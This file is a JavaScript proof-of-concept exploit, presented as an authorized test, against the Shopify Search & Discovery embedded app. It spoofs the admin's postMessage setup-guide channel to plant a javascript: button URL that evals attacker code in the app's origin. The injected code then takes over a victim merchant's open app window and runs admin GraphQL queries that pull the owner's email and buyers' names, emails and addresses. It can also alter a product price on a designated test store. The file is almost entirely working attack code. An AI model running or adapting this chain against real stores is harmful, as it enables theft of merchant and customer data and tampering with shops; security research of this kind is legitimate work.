/* Authorized security test on our own development stores only. Holds no secrets.
   Put <div id="zq2293"></div> and this script on a page of the attacker's store.
   Address: #m=run|alert|control&t=ATTACKER_APP_TOKEN (the attacker's own 60 second app token for their own store). */
var box=document.getElementById('zq2293');
box.innerHTML='<pre id="zqlog" style="white-space:pre-wrap;word-break:break-word;font-size:14px;line-height:1.4"></pre>';
(function(){
  var p=new URLSearchParams(location.hash.slice(1)), mode=p.get('m')||'alert', out=document.getElementById('zqlog');
  function log(x){out.textContent+=x+'\n';}
  var APP='https://search-and-discovery.shopifyapps.com';

  /* This function runs in the app's origin after the victim's click. */
  function attack(){
    var TEST_STORE='xenoids-sh4-c.myshopify.com', TEST_PRODUCT='zq2293-test-jacket'; /* the only thing that is changed */
    function say(x){parent.postMessage({zq:1,text:x},'*');}
    var w=window.open('https://admin.shopify.com/apps/search-and-discovery','zqvictim'), n=0;
    say('script runs on '+document.domain+'\nattacker\'s store in this frame: '+new URLSearchParams(location.search).get('shop'));
    if(!w) say('window.open was blocked');
    var i=setInterval(function(){ n++;
      try{ for(var k=0;k<w.length;k++){ try{ var f=w[k]; if(f.location.origin===location.origin&&f.shopify&&f.shopify.idToken){ clearInterval(i); go(f); return; } }catch(e){} } }catch(e){}
      if(n>120){clearInterval(i);say('the victim\'s app was not found');} },500);
    async function go(f){ try{
      async function gql(q,v){ var r=await f.fetch('shopify:admin/api/2026-10/graphql.json',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({query:q,variables:v||{}})});
        var j=await r.json(); if(!j.data) throw new Error(r.status+' '+JSON.stringify(j).slice(0,300)); return j.data; }
      var shop=new URLSearchParams(f.location.search).get('shop');
      say('\nvictim\'s store, found in the other window: '+shop);
      var a=await gql('{shop{email} staffMembers(first:1){nodes{email isShopOwner}}}');
      say('owner: '+JSON.stringify(a));
      var s=await gql('{shopifyqlQuery(query:"FROM sales SHOW total_sales GROUP BY order_name, customer_name, customer_email, billing_city, billing_postal_code SINCE -30d LIMIT 5"){tableData{rows}}}');
      say('\nbuyers and orders: '+JSON.stringify(s.shopifyqlQuery.tableData.rows));
      if(shop!==TEST_STORE){ say('not the test store, no change made'); return; }
      var P=(await gql('{products(first:1,query:"handle:'+TEST_PRODUCT+'"){nodes{id title handle variants(first:1){nodes{id price}}}}}')).products.nodes[0];
      if(!P||P.handle!==TEST_PRODUCT){ say('test product not found, no change made'); return; }
      say('\nprice of "'+P.title+'" before: '+P.variants.nodes[0].price);
      var u=await gql('mutation($p:ID!,$v:[ProductVariantsBulkInput!]!){productVariantsBulkUpdate(productId:$p,variants:$v){productVariants{price} userErrors{message}}}',{p:P.id,v:[{id:P.variants.nodes[0].id,price:'1.00'}]});
      say('changed: '+JSON.stringify(u)+'\ndone');
    }catch(e){ say('error '+e); } }
  }

  var url=mode==='control'?'/filters':mode==='run'?'javascript:void(eval(self.name))':'javascript:void(alert(document.domain))';
  /* The "setup guide" that the app expects from the Shopify admin. */
  var guide={props:{id:'g',title:'Get started',description:'Finish setting up your store',categories:[{id:'c',title:'c',tasks:[{id:'t1',title:'Continue',message:'Continue to the next step.',completed:false,image:''}]}]},
    actionRenderer:{buttons:[{id:'t1',buttons:[{id:'b',rawId:'b',text:'Continue',url:url}]}],onActionClick:{'_@f':'oac'}}};
  var f=document.createElement('iframe'); f.style.cssText='width:100%;height:260px;border:1px solid #ccc'; f.name='('+attack+')()';
  f.src=APP+'/?embedded=1&shop='+location.host+'&host='+btoa(location.host+'/admin').replace(/=+$/,'')+'&id_token='+p.get('t');
  var done=0;
  addEventListener('message',function(e){ if(e.origin!==APP) return; var d=e.data||{}; if(d.zq){ log(d.text); return; }
    if(d.type==='internal::guides::ready'&&!done){ done=1;
      var ch=new MessageChannel(), P=ch.port1;
      P.onmessage=function(ev){ var x=ev.data;
        if(x[0]===0&&x[1][1]==='getApi') P.postMessage([1,[x[1][0],undefined,{subscribe:{'_@f':'sub'},unsubscribe:{'_@f':'unsub'}}]]);
        else if(x[0]===5){ P.postMessage([6,[x[1][0],undefined,undefined]]);
          if(x[1][1]==='sub'){ log('button address sent to the app: '+url+'\n'); P.postMessage([5,['zqcall',x[1][2][0]['_@f'],[[guide]]]]); } } };
      e.source.postMessage({type:'internal::guides::init',port:ch.port2},APP,[ch.port2]); return; }
    var a=d.payload||{}; if(a.type==='APP::SESSION_TOKEN::REQUEST')
      e.source.postMessage({type:'dispatch',payload:{type:'APP::SESSION_TOKEN::RESPOND',group:'SessionToken',payload:{sessionToken:p.get('t')}}},APP); });
  box.insertBefore(f,out);
})();
